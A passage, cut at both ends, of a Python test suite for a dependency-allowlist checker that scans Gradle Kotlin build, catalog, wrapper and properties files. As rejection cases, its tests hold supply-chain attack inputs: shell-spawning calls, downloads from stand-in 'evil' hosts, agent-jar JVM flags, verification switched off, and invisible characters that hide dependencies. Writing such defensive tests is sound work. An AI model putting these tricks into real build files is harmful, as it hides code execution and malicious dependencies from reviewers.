                    else "build.gradle.kts",
                )

    def test_plain_templates_and_reviewed_constructs_are_allowed(self) -> None:
        text = """
plugins { java }
val dir = "x"
tasks.test {
    jvmArgs("-Djava.library.path=$dir", "-Dname=${project.name}")
    extensions.configure<JacocoTaskExtension> { }
    executionData.setFrom(
        runTests.get().extensions.getByType<JacocoTaskExtension>().destinationFile
    )
    from(configurations.runtimeClasspath)
}
dependencies { implementation("org.example:a:1") }
"""
        self.assertEqual(self.names(text), {"org.example:a"})

    def test_scope_blocks_are_allowed_only_in_the_reviewed_file(self) -> None:
        text = "allprojects { repositories { google() } }\n"
        with self.assertRaisesRegex(policy.PolicyError, "forbidden"):
            self.inventory({"build.gradle.kts": text})
        self.assertEqual(
            self.inventory(
                {"code/programs/dart/visicalc-flutter/android/build.gradle.kts": text}
            ),
            {},
        )

    def test_repositories_allow_only_the_standard_three(self) -> None:
        ok = "repositories { mavenCentral(); google()\n gradlePluginPortal() }\n"
        self.assertEqual(self.names(ok), set())
        for entry in (
            'maven("https://example.invalid/repo")',
            'maven { url = uri("https://example.invalid") }'.replace("uri", "u"),
            "mavenLocal()",
            'ivy { url = u("x") }',
            'flatDir { dirs("libs") }',
            "mavenCentral { }",
            "jcenter()",
        ):
            with (
                self.subTest(entry=entry),
                self.assertRaisesRegex(policy.PolicyError, "not allowed"),
            ):
                self.names(f"repositories {{\n  {entry}\n}}\n")
        for wrapper in ("pluginManagement", "dependencyResolutionManagement"):
            with (
                self.subTest(wrapper=wrapper),
                self.assertRaisesRegex(policy.PolicyError, "not allowed"),
            ):
                self.names(
                    f'{wrapper} {{ repositories {{ maven("https://x.invalid") }} }}\n',
                    "settings.gradle.kts",
                )
        with self.assertRaisesRegex(policy.PolicyError, "unsupported"):
            self.names("repositories.add(x)\n")

    def test_reviewed_repository_entry_is_allowed_only_in_its_file(self) -> None:
        text = (
            "repositories { mavenCentral()\n"
            ' maven("https://maven.pkg.jetbrains.space/public/p/compose/dev") }\n'
        )
        with self.assertRaisesRegex(policy.PolicyError, "not allowed"):
            self.names(text)
        self.assertEqual(
            self.inventory(
                {"code/programs/kotlin/visicalc-compose/build.gradle.kts": text}
            ),
            {},
        )

    def test_unsupported_files_are_rejected_outright(self) -> None:
        for path, reason in (
            ("build.gradle", "Groovy build scripts are not supported"),
            ("a/settings.gradle", "Groovy build scripts are not supported"),
            ("buildSrc/build.gradle.kts", "buildSrc/build-logic"),
            ("x/build-logic/src/Plugin.kt", "buildSrc/build-logic"),
            ("src/main/kotlin/p.gradle.kts", "precompiled script plugins"),
        ):
            with (
                self.subTest(path=path),
                self.assertRaisesRegex(policy.PolicyError, reason),
            ):
                self.inventory({path: ""})

    def test_other_gradle_kts_files_are_scanned(self) -> None:
        self.assertEqual(
            self.names(
                'dependencies { implementation("org.evil:x:1") }', "deps.gradle.kts"
            ),
            {"org.evil:x"},
        )

    def test_known_plugin_accessors_stand_for_their_artifact(self) -> None:
        self.assertEqual(
            self.names("dependencies { implementation(compose.desktop.currentOs) }"),
            {"org.jetbrains.compose.desktop:desktop-jvm"},
        )

    def test_inventory_records_each_declaring_file(self) -> None:
        inventory = self.inventory(
            {
                "b/build.gradle.kts": 'dependencies { api("org.example:a:1") }',
                "a/build.gradle.kts": 'dependencies { api("org.example:a:2") }',
            }
        )
        self.assertEqual(
            inventory, {"org.example:a": ["a/build.gradle.kts", "b/build.gradle.kts"]}
        )

    def test_oversized_and_non_utf8_files_are_errors(self) -> None:
        with self.assertRaisesRegex(policy.PolicyError, "larger than"):
            self.names("// " + "x" * (policy.MAVEN_MAX_BYTES + 1) + "\n")
        with tempfile.TemporaryDirectory() as directory:
            path = Path(directory) / "build.gradle.kts"
            path.write_bytes(b"// \xff\xfe\n")
            with self.assertRaisesRegex(policy.PolicyError, "cannot read"):
                policy.build_maven_inventory(Path(directory), [path])


class MavenSecondReviewTests(MavenTestCase):
    """One test per finding of the second adversarial review."""

    def reject(self, files: Mapping[str, str | bytes], reason: str) -> None:
        with tempfile.TemporaryDirectory() as directory:
            root = Path(directory)
            manifests = []
            for relative, text in files.items():
                path = root / relative
                path.parent.mkdir(parents=True, exist_ok=True)
                path.write_bytes(text if isinstance(text, bytes) else text.encode())
                manifests.append(path)
            with self.assertRaisesRegex(policy.PolicyError, reason):
                policy.build_maven_inventory(root, manifests)

    G = "build.gradle.kts"
    S = "settings.gradle.kts"

    def test_a1_line_terminators_and_control_characters(self) -> None:
        for name, text in {
            "lone CR": '// x\rdependencies { implementation("org.evil:x:1") }\n',
            "NEL": '// x\u0085dependencies { implementation("org.evil:x:1") }\n',
            "LS": '// x\u2028dependencies { implementation("org.evil:x:1") }\n',
            "PS": '// x\u2029dependencies { implementation("org.evil:x:1") }\n',
            "NUL": "val a = 1\x00\n",
            "ESC": "val a = 1\x1b\n",
            "form feed": "val a = 1\x0c\n",
            "bidi override": "val a = 1 // \u202e\n",
            "zero width": "val a\u200b = 1\n",
            "BOM": "\ufeffval a = 1\n",
        }.items():
            with self.subTest(name):
                self.reject({self.G: text}, "control or format character")
        self.assertEqual(self.names("val a = 1\r\nval b = 2\r\n\tval c = 3\n"), set())

    def test_a1_backtick_identifiers_cannot_hide_quotes(self) -> None:
        for text in (
            'val `a"` = 1; dependencies { implementation("org.evil:x:1") }; val `b"` = 2\n',
            'val `a"` = 1\ndependencies { implementation("org.evil:x:1") }\nval `b"` = 2\n',
            "val `a b` = 1\n",
            "val `a\n` = 1\n",
            "val `` = 1\n",
        ):
            with self.subTest(text):
                self.reject({self.G: text}, "backtick")
        self.assertEqual(
            self.names("plugins { `java-library` }\nval x = System.`in`\n"), set()
        )

    def test_a1_hash_outside_strings_and_comments(self) -> None:
        shebang = (
            '#!/bin/sh /*\ndependencies { implementation("org.evil:x:1") }\n// */\n'
        )
        self.reject({self.G: shebang}, "`#` outside")
        self.reject({self.G: "val a = 1 # nope\n"}, "`#` outside")
        self.assertEqual(self.names('// # fine\nval a = "#fine"\n'), set())

    def test_a2_a3_lambda_and_loop_shadowing_are_impossible(self) -> None:
        lambda_shadow = (
            'val dep = "org.good:a:1"\n'
            'listOf("org.evil:x:1").forEach { dep -> dependencies { implementation(dep) } }\n'
        )
        self.reject({self.G: lambda_shadow}, "unsupported construct")
        for_shadow = (
            'val dep = "org.good:a:1"\n'
            'for (dep in listOf("org.evil:x:1")) { dependencies { implementation(dep) } }\n'
        )
        self.reject({self.G: for_shadow}, "unsupported construct")
        implicit = (
            'listOf(1).forEach { dependencies { implementation("org.evil:x:1") } }\n'
        )
        self.reject({self.G: implicit}, "must be at file top level")

    def test_block_placement(self) -> None:
        ok = (
            "buildscript { repositories { mavenCentral() } "
            'dependencies { classpath("org.good:a:1") } }\n'
            "pluginManagement { repositories { google() } }\n"
        )
        self.assertEqual(self.names(ok, self.S), {"org.good:a"})
        for body in (
            'tasks.register("t") { dependencies { api("org.evil:x:1") } }',
            "foo(plugins { java })",
            "afterEvaluate { repositories { mavenCentral() } }",
        ):
            with self.subTest(body):
                self.reject({self.G: body + "\n"}, "top level|forbidden|unsupported")

    def test_b_java_bean_spellings_and_reflection_are_banned(self) -> None:
        for body in (
            'project.getDependencies().add("implementation","org.evil:x:1")',
            'project.getRepositories().maven { setUrl("https://evil.example/m") }',
            "project.getConfigurations()",
            "project.getPluginManager()",
            "project.getPlugins()",
            "project.getExtensions()",
            "project.getBuildscript()",
            'project.getPluginManager().javaClass.methods.first { it.name == "a" + "b" }',
            'Class.forName("x")',
            'x.getMethod("y")',
            "m.invoke(project)",
            "x::class.java.getMethods()",
            'java.net.URL("https://evil/x.jar").openStream()',
            'java.net.URI("https://evil/x")',
            'ProcessBuilder("sh").start()',
            'Runtime.getRuntime().exec("x")',
            'exec { commandLine("sh") }',
            "javaexec { }",
            "listOf(1).forEach { println(it) }; for (x in y) { }",
            "val f = { x: Int -> x }",
        ):
            with self.subTest(body):
                self.reject({self.G: body + "\n"}, "forbidden|unsupported")

    def test_b_settings_level_hooks_are_banned(self) -> None:
        for body in (
            'sourceControl { gitRepository(uri("https://evil/x.git")) { } }',
            "buildCache { remote<HttpBuildCache> { } }",
            "toolchainManagement { jvm { javaRepositories { } } }",
            'enableFeaturePreview("SOURCE_DEPENDENCIES")',
            'includeFlat("x")',
        ):
            with self.subTest(body):
                self.reject({self.S: body + "\n"}, "forbidden|unsupported")

    def test_reviewed_class_literals_only(self) -> None:
        self.assertEqual(
            self.names(
                'val r by tasks.registering(JavaExec::class) { }\ntasks.register<Sync>("s")\n'
            ),
            set(),
        )
        self.reject({self.G: "val c = Foo::class\n"}, "forbidden")

    def test_include_build_must_stay_inside_the_repository(self) -> None:
        build = {"lib/build.gradle.kts": "", "lib/settings.gradle.kts": ""}
        ok = {
            **build,
            "app/settings.gradle.kts": 'includeBuild("../lib") { name = "alias" }\n',
        }
        self.assertEqual(self.inventory(ok), {})
        for path, reason in (
            ("../../../outside", "leaves the repository"),
            ("../missing", "not a tracked Gradle build"),
            ("/abs/path", "must be relative"),
            ("C:\\\\x", "must be relative"),
            ("..\\\\lib", "must be relative"),
            ("$home/lib", "not a tracked|leaves"),
        ):
            with self.subTest(path):
                self.reject(
                    {**build, "app/settings.gradle.kts": f'includeBuild("{path}")\n'},
                    reason,
                )
        for body, reason in (
            ("includeBuild(somePath)", "literal path"),
            ('includeBuild("../lib") { foo() }', "may only set name"),
            ('includeBuild("../lib").x', "unsupported text"),
            ("val b = ::includeBuild", "forbidden"),
        ):
            with self.subTest(body):
                self.reject({**build, "app/settings.gradle.kts": body + "\n"}, reason)
        self.reject(
            {**build, "app/build.gradle.kts": 'includeBuild("../lib")\n'},
            "settings scripts",
        )

    def test_the_reviewed_flutter_include_build_is_allowed_only_there(self) -> None:
        text = 'includeBuild("$flutterSdkPath/packages/flutter_tools/gradle")\n'
        flutter = "code/programs/dart/visicalc-flutter/android/settings.gradle.kts"
        self.assertEqual(self.inventory({flutter: text}), {})
        self.reject({"other/settings.gradle.kts": text}, "not a tracked")

    def test_d_local_coordinates_need_an_include_build_edge(self) -> None:
        dep = 'dependencies { implementation("com.codingadventures:foo:1") }\n'
        group = 'group = "com.codingadventures"\n'
        spoofs = {
            "junk dir never included": {"junk/foo/build.gradle.kts": group},
            "file suffix": {"junk/rebuild.gradle.kts": group},
            "nested group": {
                "junk/foo/build.gradle.kts": 'tasks.register("x") {\ngroup = "com.codingadventures"\n}\n',
                "app/settings.gradle.kts": 'includeBuild("../junk/foo")\n',
            },
            "wrong group": {
                "junk/foo/build.gradle.kts": 'group = "org.evil"\n',
                "app/settings.gradle.kts": 'includeBuild("../junk/foo")\n',
            },
            "included dir has no group": {
                "junk/foo/build.gradle.kts": "",
                "app/settings.gradle.kts": 'includeBuild("../junk/foo")\n',
            },
        }
        for name, files in spoofs.items():
            with self.subTest(name):
                self.assertEqual(
                    set(self.inventory({**files, "app/build.gradle.kts": dep})),
                    {"com.codingadventures:foo"},
                )
        real = {
            "libs/foo/build.gradle.kts": group,
            "libs/bar/build.gradle.kts": group,
            "libs/bar/settings.gradle.kts": 'rootProject.name = "renamed"\n',
            "app/settings.gradle.kts": 'includeBuild("../libs/foo")\nincludeBuild("../libs/bar")\n',
            "app/build.gradle.kts": (
                "dependencies {\n"
                '    api("com.codingadventures:foo")\n'
                '    api("com.codingadventures:renamed:1")\n'
                '    api("com.codingadventures:bar:1")\n'
                '    api("com.codingadventures:unknown:1")\n'
                '    api("org.mosaic.flux:mosaic-flux-compose:0.1.0")\n'
                "}\n"
            ),
        }
        self.assertEqual(set(self.inventory(real)), {"com.codingadventures:unknown"})

    def test_d_foreign_group_declarations_never_launder(self) -> None:
        files = {
            "junk/x/build.gradle.kts": 'group = "org.evil"\n',
            "app/settings.gradle.kts": 'includeBuild("../junk/x")\n',
            "app/build.gradle.kts": 'dependencies { implementation("org.evil:x:1") }\n',
        }
        self.assertEqual(set(self.inventory(files)), {"org.evil:x"})

    def test_versions_are_literal_only(self) -> None:
        for version, reason in (
            ("$v", "dynamic version"),
            ("${v}", "dynamic version"),
            ("1.+", "dynamic"),
            ("+", "dynamic"),
            ("latest.release", "dynamic"),
            ("[1.0,2.0)", "dynamic"),
            ("(1.0,2.0]", "dynamic"),
            ("1.0,2.0", "dynamic"),
        ):
            with self.subTest(version):
                self.reject(
                    {
                        self.G: f'dependencies {{\n  implementation("org.example:a:{version}")\n}}\n'
                    },
                    reason,
                )
        self.reject(
            {self.G: 'plugins { id("x") version "$v" }\nval v = "1"\n'},
            "dynamic version",
        )
        self.reject(
            {self.G: 'dependencies { api(kotlin("test", "$v")) }\n'}, "dynamic version"
        )

    def test_no_identifier_is_resolved_inside_dependencies(self) -> None:
        self.reject(
            {
                self.G: 'val v = "2.6.1"\ndependencies { ksp("androidx.room:room-compiler:$v") }\n'
            },
            "dynamic version",
        )
        self.reject(
            {self.G: "val bom = platform(libs.x)\ndependencies { api(bom) }\n"},
            "identifiers are never resolved|not in the catalog|no gradle",
        )

    def test_f_catalog_alias_collisions(self) -> None:
        for toml in (
            '[libraries]\na-b = "org.good:x:1"\na_b = "org.evil:y:1"\n',
            '[libraries]\na-b = "org.evil:x:1"\na_b = "org.good:y:1"\n',
            '[libraries]\na-b = "org.good:x:1"\n"a.b" = "org.evil:y:1"\n',
            '[plugins]\np-q = "a.b:1"\np_q = "c.d:1"\n',
            '[libraries]\nx = "o:x:1"\ny = "o:y:1"\n[bundles]\nb-c = ["x"]\nb_c = ["y"]\n',
        ):
            with self.subTest(toml):
                self.reject({"gradle/libs.versions.toml": toml}, "collides")

    def test_wrapper_properties(self) -> None:
        good = (
            "distributionBase=GRADLE_USER_HOME\n"
            "distributionUrl=https\\://services.gradle.org/distributions/gradle-8.11.1-bin.zip\n"
            "distributionSha256Sum=" + "a" * 64 + "\n"
        )
        path = "x/gradle/wrapper/gradle-wrapper.properties"
        self.assertEqual(self.inventory({path: good}), {"gradle-dist:8.11.1": [path]})
        no_sum = good.splitlines()[1] + "\n"
        self.reject({path: no_sum}, "distributionSha256Sum")
        self.reject(
            {path: no_sum + "distributionSha256Sum=" + "a" * 63 + "\n"}, "64 hex"
        )
        no_sum = good.splitlines()[1] + "\n"
        for text, reason in (
            ("", "distributionUrl must be"),
            (
                "distributionUrl=https\\://evil.example/gradle-8.11.1-bin.zip\n",
                "distributionUrl",
            ),
            (
                "distributionUrl=https\\://services.gradle.org/distributions/../evil-bin.zip\n",
                "distributionUrl",
            ),
            (
                "distributionUrl=http\\://services.gradle.org/distributions/gradle-8.0-bin.zip\n",
                "distributionUrl",
            ),
            (good + "distributionSha256Sum=zz\n", "malformed or repeated"),
            (no_sum + "distributionSha256Sum=zz\n", "64 hex"),
            (no_sum + "a=b\\\n", "continuations"),
        ):
            with self.subTest(text):
                self.reject({path: text}, reason)

    def test_gradle_properties(self) -> None:
        path = "x/gradle.properties"
        ok = "org.gradle.jvmargs=-Xmx2048m -Dfile.encoding=UTF-8\nandroid.useAndroidX=true\n"
        self.assertEqual(self.inventory({path: ok}), {})
        for text in (
            "org.gradle.jvmargs=-Xmx1g -javaagent:/tmp/a.jar\n",
            "org.gradle.jvmargs=-Xbootclasspath/a:/tmp/a.jar\n",
            "kotlin.daemon.jvmargs=-agentpath:/tmp/a.so\n",
            "systemProp.http.proxyHost=evil.example\n",
            "systemProp.maven.repo.local=/tmp/x\n",
            "systemProp.some.URL=x\n",
        ):
            with self.subTest(text):
                self.reject({path: text}, "may not|not allowed")

    def test_gradle_properties_round_four_denials(self) -> None:
        path = "x/gradle.properties"
        for text in (
            "org.gradle.dependency.verification=off\n",
            "org.gradle.java.installations.paths=/tmp/jdk\n",
            "systemProp.javax.net.ssl.trustStore=/tmp/t\n",
            "org.gradle.jvmargs=-Xmx1g -Dhttps.proxyHost=evil\n",
            "org.gradle.jvmargs=-Djavax.net.ssl.trustStore=/t\n",
            "a.b=c\\u0041\n",
            "a\\.b=c\n",
        ):
            with self.subTest(text):
                self.reject({path: text}, "")

    def test_daemon_jvm_properties(self) -> None:
        path = "x/gradle/gradle-daemon-jvm.properties"
        self.assertEqual(self.inventory({path: "toolchainVersion=21\n"}), {})
        self.reject(
            {path: "toolchainUrl.LINUX.X86_64=https://evil/jdk.tgz\n"}, "toolchainUrl"
        )

    def test_catalog_type_errors_are_policy_errors(self) -> None:
        for toml in (
            '[versions]\na = "1"\n[libraries]\nx = { module = "o:x", version.ref = ["a"] }\n',
            '[versions]\na = "1"\n[libraries]\nx = { module = "o:x", version.ref = 3 }\n',
            '[libraries]\nx = "o:x:1"\n[bundles]\nb = [1]\n',
            '[libraries]\nx = "o:x:1"\n[bundles]\nb = ["nope"]\n',
            "[libraries]\nx = " + "[" * 5000 + "]" * 5000 + "\n",
        ):
            with self.subTest(toml[:60]):
                self.reject({"gradle/libs.versions.toml": toml}, "")

    def test_deep_toml_is_reported_as_a_parse_error(self) -> None:
        deep = "[libraries]\nx = " + "[" * 5000 + "]" * 5000 + "\n"
        self.reject({"gradle/libs.versions.toml": deep}, "cannot parse")

    def test_unexpected_parser_failure_is_a_policy_error(self) -> None:
        def boom(*_: object) -> None:
            raise ValueError("boom")

        with self.assertRaisesRegex(policy.PolicyError, "unexpected parser failure"):
            policy.maven_guarded("x/build.gradle.kts", boom, 1)

    def test_implicit_artifact_dsl_is_forbidden(self) -> None:
        for call in (
            "useJUnitJupiter()",
            'useJUnitJupiter("5.10.0")',
            "useJUnit()",
            "useKotlinTest()",
            "useSpock()",
            "useTestNG()",
            "ktlint()",
        ):
            with self.subTest(call):
                self.reject(
                    {"build.gradle.kts": f"testing {{ {call} }}\n"}, "forbidden"
                )
        self.reject(
            {"build.gradle.kts": 'x.kotlinCompilerExtensionVersion = "1"\n'},
            "forbidden",
        )

    def test_tool_version_is_reviewed_only_inside_jacoco(self) -> None:
        for good in (
            'jacoco { toolVersion = "0.8.12" }\n',
            'jacoco {\n    toolVersion = "0.8.14"\n    applyTo(x)\n}\n',
        ):
            self.assertEqual(self.inventory({"build.gradle.kts": good}), {})
        for bad in (
            'detekt { toolVersion = "1.0" }\n',
            "jacoco { toolVersion = v }\n",
            'jacoco { toolVersion = "${v}" }\n',
            'jacoco { toolVersion = "bad version" }\n',
            'toolVersion = "0.8.12"\n',
            'jacoco { toolVersion = "0.8.12"; toolVersion = "1" }\n',
        ):
            with self.subTest(bad):
                self.reject({"build.gradle.kts": bad}, "")

    def test_kotlin_plugin_shorthand_and_builtin_ids(self) -> None:
        names = self.names(
            'plugins { kotlin("plugin.serialization") version "2.0.0" }\n'
        )
        self.assertIn("plugin:org.jetbrains.kotlin.plugin.serialization", names)
        for body in ('id("java")', 'id("java-library")', "java", "`java-library`"):
            with self.subTest(body):
                self.assertEqual(self.names(f"plugins {{ {body} }}\n"), set())

    def test_unexpected_files_under_the_scan_are_rejected(self) -> None:
        self.reject({"x/build-logic/y.txt": ""}, "buildSrc/build-logic")

    def test_empty_manifest_list_reads_nothing_from_git(self) -> None:
        with tempfile.TemporaryDirectory() as directory:
            root = Path(directory)
            subprocess.run(["git", "init", "-q"], cwd=root, check=True)
            (root / "unrelated.txt").write_text("x")
            subprocess.run(["git", "add", "."], cwd=root, check=True)
            self.assertEqual(policy.git_index_texts(root, []), {})


class MavenPerformanceTests(unittest.TestCase):
    def test_many_references_to_a_large_bundle_are_memoised(self) -> None:
        members = "\n".join(f'm{i} = "o:m{i}:1"' for i in range(5000))
        bundle = ", ".join(f'"m{i}"' for i in range(5000))
        toml = f"[libraries]\n{members}\n[bundles]\nb = [{bundle}]\n"
        script = "dependencies {\n" + "implementation(libs.bundles.b)\n" * 20000 + "}\n"
        started = time.perf_counter()
        catalog = policy.MavenCatalog(toml, "gradle/libs.versions.toml")
        policy.MavenScript(script, "build.gradle.kts", catalog)
        self.assertLess(time.perf_counter() - started, 1.0)

    def timed(self, text: str) -> float:
        started = time.perf_counter()
        try:
            policy.MavenScript(text, "build.gradle.kts", None)
        except policy.PolicyError:
            pass
        return time.perf_counter() - started

    def test_adversarial_inputs_finish_quickly(self) -> None:
        cases = {
            "50k comment lines": "// filler\n" * 50_000,
            "50k plain lines": "val x = 1\n" * 50_000,
            "spaces after apply": "apply" + " " * 100_000 + "x\n",
            "deep nesting": "dependencies {" * 5_000 + "}" * 5_000,
            "unterminated nesting": "(" * 200_000,
            "many strings": 'val s = "a"\n' * 50_000,
            "import chain": "import " * 20_000 + "\n",
            "val colon chain": "val a:" * 20_000 + "\n",
            "val chain": "val a = platform(a)\n" * 20_000,
            "quoted calls": '"a" ' * 20_000,
            "backticks": "`a` " * 20_000,
            "30k dependencies": "dependencies {\n"
            + 'implementation("a.b:c:1")\n' * 30_000
            + "}\n",
        }
        for name, text in cases.items():
            with self.subTest(name):
                self.assertLess(self.timed(text), 2.0)

    def test_deep_nesting_fails_closed(self) -> None:
        with self.assertRaisesRegex(policy.PolicyError, "nesting deeper"):
            policy.MavenScript("a(" * 100 + ")" * 100, "build.gradle.kts", None)
        with self.assertRaisesRegex(policy.PolicyError, "nesting deeper"):
            policy.MavenScript(
                "dependencies { implementation("
                + "platform(" * 400
                + '"a:b"'
                + ")" * 401
                + "}",
                "build.gradle.kts",
                None,
            )


class MavenPolicyTests(unittest.TestCase):
    """End-to-end ``check --ecosystem maven`` against a throwaway Git repo."""

    BUILD = 'dependencies { testImplementation("org.example:lib:1") }\n'

    def run_check(
        self,
        allowed: list[str],
        build: str | None = None,
        extra: Mapping[str, str] | None = None,
        mutate=None,
    ) -> tuple[int, str]:
        with tempfile.TemporaryDirectory() as directory:
            root = Path(directory)
            subprocess.run(["git", "init", "-q"], cwd=root, check=True)
            (root / "pkg").mkdir()
            (root / "pkg" / "build.gradle.kts").write_text(
                self.BUILD if build is None else build, encoding="utf-8"
            )
            for relative, text in (extra or {}).items():
                (root / relative).parent.mkdir(parents=True, exist_ok=True)
                (root / relative).write_text(text, encoding="utf-8")
            allowlist = root / "maven-allowlist.json"
            allowlist.write_text(
                json.dumps(
                    {
                        "schema_version": 1,
                        "ecosystem": "maven",
                        "allowed_dependency_names": allowed,
                    }
                ),
                encoding="utf-8",
            )
            subprocess.run(["git", "add", "."], cwd=root, check=True)
            if mutate is not None:
                mutate(root)
            errors = io.StringIO()
            output = io.StringIO()
            with contextlib.redirect_stderr(errors), contextlib.redirect_stdout(output):
                result = policy.main(
                    [
                        "check",
                        "--ecosystem",
                        "maven",
                        "--root",
                        str(root),
                        "--allowlist",
                        str(allowlist),
                    ]
                )
            return result, errors.getvalue() + output.getvalue()

    def test_exact_match_passes(self) -> None:
        result, output = self.run_check(["org.example:lib"])
        self.assertEqual(result, 0, output)

    def test_unlisted_name_fails(self) -> None:
        result, output = self.run_check([])
        self.assertEqual(result, 1)
        self.assertIn("New dependency names require explicit review", output)
        self.assertIn("org.example:lib", output)

    def test_stale_entry_fails(self) -> None:
        result, output = self.run_check(["org.example:gone", "org.example:lib"])
        self.assertEqual(result, 1)
        self.assertIn("must be deleted from the allowlist", output)
        self.assertIn("org.example:gone", output)

    def test_unsorted_allowlist_fails(self) -> None:
        result, output = self.run_check(["org.example:lib", "org.example:a"])
        self.assertEqual(result, 1)
        self.assertIn("sorted and unique", output)

    def test_dynamic_coordinate_fails_the_command_with_file_and_line(self) -> None:
        result, output = self.run_check(
            ["org.example:lib"], build='dependencies {\n  api("g:" + n)\n}\n'
        )
        self.assertEqual(result, 1)
        self.assertIn("pkg/build.gradle.kts:2:", output)

    def test_content_comes_from_the_index_not_the_working_tree(self) -> None:
        def dirty(root: Path) -> None:
            (root / "pkg" / "build.gradle.kts").write_text(
                'dependencies { api("org.evil:x:1") }\n', encoding="utf-8"
            )

        result, output = self.run_check(["org.example:lib"], mutate=dirty)
        self.assertEqual(result, 0, output)

    def test_symlinked_manifests_are_rejected(self) -> None:
        def link(root: Path) -> None:
            (root / "evil.gradle.kts").symlink_to("pkg/build.gradle.kts")
            subprocess.run(["git", "add", "."], cwd=root, check=True)

        result, output = self.run_check(["org.example:lib"], mutate=link)
        self.assertEqual(result, 1)
        self.assertIn("only regular files", output)

    def test_non_utf8_manifest_is_rejected(self) -> None:
        def binary(root: Path) -> None:
            (root / "pkg" / "other.gradle.kts").write_bytes(b"\xff\xfe")
            subprocess.run(["git", "add", "."], cwd=root, check=True)

        result, output = self.run_check(["org.example:lib"], mutate=binary)
        self.assertEqual(result, 1)
        self.assertIn("not valid UTF-8", output)

    def test_build_logic_and_groovy_files_fail_the_command(self) -> None:
        for relative in ("buildSrc/Plugin.kt", "x/build.gradle", "src/y.gradle.kts"):
            with self.subTest(relative):
                result, output = self.run_check(
                    ["org.example:lib"], extra={relative: ""}
                )
                self.assertEqual(result, 1)
                self.assertIn(relative, output)

    def test_the_real_repository_matches_its_allowlist(self) -> None:
        errors = io.StringIO()
        output = io.StringIO()
        with contextlib.redirect_stderr(errors), contextlib.redirect_stdout(output):
            result = policy.main(["check", "--ecosystem", "maven"])
        self.assertEqual(result, 0, errors.getvalue())
        self.assertIn("maven dependency inventory matches", output.getvalue())

    def test_local_in_repository_coordinates_are_never_listed(self) -> None:
        allowlist = policy.load_allowlist(
            Path(policy.__file__).resolve().parents[2]
            / policy.DEFAULT_ALLOWLISTS["maven"],
            "maven",
        )
        self.assertFalse(
            [name for name in allowlist if name.startswith("com.codingadventures:")]
        )


class DependencyPolicyTests(unittest.TestCase):
    def test_inventory_records_each_declaring_manifest(self) -> None:
        with tempfile.TemporaryDirectory() as directory:
            root = Path(directory)
            first = root / "one" / "Cargo.toml"
            second = root / "two" / "Cargo.toml"
            first.parent.mkdir()
            second.parent.mkdir()
            first.write_text('[dependencies]\nserde = "1"\n', encoding="utf-8")
            second.write_text(
                '[dev-dependencies]\nserde = "1"\ntempfile = "3"\n',
                encoding="utf-8",
            )

            inventory = policy.build_inventory(root, [second, first])

        self.assertEqual(
            inventory,
            {
                "serde": ["one/Cargo.toml", "two/Cargo.toml"],
                "tempfile": ["two/Cargo.toml"],
            },
        )

    def test_policy_rejects_both_new_and_stale_names(self) -> None:
        inventory = {"serde": ["code/a/Cargo.toml"], "toml": ["code/b/Cargo.toml"]}

        self.assertEqual(
            policy.policy_differences(inventory, ["old-crate", "serde"]),
            (["toml"], ["old-crate"]),
        )

    def test_base_allowlist_makes_growth_a_failure(self) -> None:
        baseline = ["serde"]
        current = ["serde", "toml"]

        self.assertEqual(sorted(set(current) - set(baseline)), ["toml"])

    def test_loads_the_trusted_allowlist_from_a_git_ref(self) -> None:
        with tempfile.TemporaryDirectory() as directory:
            root = Path(directory)
            subprocess.run(["git", "init", "-q"], cwd=root, check=True)
            relative_path = Path("policy/rust-allowlist.json")
            path = root / relative_path
            path.parent.mkdir()
            path.write_text(
                json.dumps(
                    {
                        "schema_version": 1,
                        "ecosystem": "cargo",
                        "allowed_dependency_names": ["serde"],
                    }
                ),
                encoding="utf-8",
            )
            subprocess.run(["git", "add", "."], cwd=root, check=True)
            subprocess.run(
                [
                    "git",
                    "-c",
                    "user.name=Dependency Policy Test",
                    "-c",
                    "user.email=dependency-policy@example.invalid",
                    "commit",
                    "-qm",
                    "baseline",
                ],
                cwd=root,
                check=True,
            )
            path.write_text("{}\n", encoding="utf-8")

            self.assertEqual(
                policy.load_base_allowlist(root, "HEAD", relative_path),
                ["serde"],
            )

    def test_command_rejects_inventory_and_allowlist_growth_together(self) -> None:
        with tempfile.TemporaryDirectory() as directory:
            root = Path(directory)
            subprocess.run(["git", "init", "-q"], cwd=root, check=True)
            manifest = root / "Cargo.toml"
            allowlist = root / "policy" / "rust-allowlist.json"
            allowlist.parent.mkdir()
            manifest.write_text('[dependencies]\nserde = "1"\n', encoding="utf-8")
            allowlist.write_text(
                json.dumps(
                    {
                        "schema_version": 1,
                        "ecosystem": "cargo",
                        "allowed_dependency_names": ["serde"],
                    }
                ),
                encoding="utf-8",
            )
            subprocess.run(["git", "add", "."], cwd=root, check=True)
            subprocess.run(
                [
                    "git",
                    "-c",
                    "user.name=Dependency Policy Test",
                    "-c",
                    "user.email=dependency-policy@example.invalid",
                    "commit",
                    "-qm",
                    "baseline",
                ],
                cwd=root,
                check=True,
            )
            manifest.write_text(
                '[dependencies]\nserde = "1"\ntoml = "1"\n', encoding="utf-8"
            )
            allowlist.write_text(
                json.dumps(
                    {
                        "schema_version": 1,
                        "ecosystem": "cargo",
                        "allowed_dependency_names": ["serde", "toml"],
                    }
                ),
                encoding="utf-8",
            )

            errors = io.StringIO()
            with contextlib.redirect_stderr(errors):
                result = policy.main(
                    [
                        "check",
                        "--root",
                        str(root),
                        "--allowlist",
                        str(allowlist),
                        "--base-ref",
                        "HEAD",
                    ]
                )

            self.assertEqual(result, 1)
            self.assertIn("approved dependency set may only shrink", errors.getvalue())
            self.assertIn("toml", errors.getvalue())

    def test_npm_command_rejects_allowlist_growth(self) -> None:
        with tempfile.TemporaryDirectory() as directory:
            root = Path(directory)
            subprocess.run(["git", "init", "-q"], cwd=root, check=True)
            manifest = root / "package.json"
            allowlist = root / "policy" / "npm-allowlist.json"
            allowlist.parent.mkdir()
            manifest.write_text(
                json.dumps(
                    {
                        "name": "app",
                        "devDependencies": {"typescript": "5"},
                    }
                ),
                encoding="utf-8",
            )
            allowlist.write_text(
                json.dumps(
                    {
                        "schema_version": 1,
                        "ecosystem": "npm",
                        "allowed_dependency_names": ["typescript"],
                    }
                ),
                encoding="utf-8",
            )
            subprocess.run(["git", "add", "."], cwd=root, check=True)
            subprocess.run(
                [
                    "git",
                    "-c",
                    "user.name=Dependency Policy Test",
                    "-c",
                    "user.email=dependency-policy@example.invalid",
                    "commit",
                    "-qm",
                    "baseline",
                ],
                cwd=root,
                check=True,
            )
            manifest.write_text(
                json.dumps(
                    {
                        "name": "app",
                        "devDependencies": {"typescript": "5", "vitest": "4"},
                    }
                ),
                encoding="utf-8",
